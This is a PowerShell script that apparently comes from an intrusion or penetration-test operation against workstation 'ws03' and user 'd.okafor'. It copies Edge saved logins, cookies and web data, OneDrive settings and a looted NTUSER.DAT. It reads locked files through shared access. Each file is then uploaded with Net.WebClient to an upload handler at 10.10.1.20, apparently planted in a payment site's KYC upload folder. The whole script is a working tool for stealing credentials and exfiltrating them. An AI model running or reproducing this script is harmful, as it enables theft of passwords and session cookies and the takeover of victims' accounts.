$ErrorActionPreference='Continue'
$W='ws03'; $U='d.okafor'; $P='C:\Temp\push'; New-Item -ItemType Directory -Force $P | Out-Null
$wc=New-Object Net.WebClient
$R="C:\Users\$U"
$files=@(
 "$R\AppData\Local\Microsoft\Edge\User Data\Default\Login Data",
 "$R\AppData\Local\Microsoft\Edge\User Data\Default\Login Data For Account",
 "$R\AppData\Local\Microsoft\Edge\User Data\Default\Network\Cookies",
 "$R\AppData\Local\Microsoft\Edge\User Data\Default\Web Data",
 "$R\AppData\Local\Microsoft\Edge\User Data\Default\Preferences",
 "$R\AppData\Local\Microsoft\OneDrive\settings\Personal\ECSConfig.json",
 "$R\AppData\Local\Microsoft\OneDrive\settings\Personal\global.ini",
 "$R\AppData\Local\Microsoft\OneDrive\settings\Personal\SettingsDatabase.db",
 "C:\Temp\loot\ws03\NTUSER.DAT"
)
function Grab($s,$t){ $fs=[IO.File]::Open($s,[IO.FileMode]::Open,[IO.FileAccess]::Read,[IO.FileShare]::ReadWrite); $ms=New-Object IO.MemoryStream; $fs.CopyTo($ms); $fs.Close(); [IO.File]::WriteAllBytes($t,$ms.ToArray()) }
foreach($s in $files){
  if(-not (Test-Path -LiteralPath $s)){ "MISS $s"; continue }
  $rel=$s.Replace('C:\Users\'+$U+'\','').Replace('C:\Temp\loot\'+$W+'\','')
  $n="i230_$W" + '__' + ($rel -replace '\\','__' -replace ' ','_')
  $t="$P\$n"
  try { Grab $s $t } catch { "READFAIL $s $($_.Exception.Message)"; continue }
  try { $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n, $t) | Out-Null; "UP $((Get-Item $t).Length) $n" } catch { "UPERR $n $($_.Exception.Message)" }
}
"=== END"
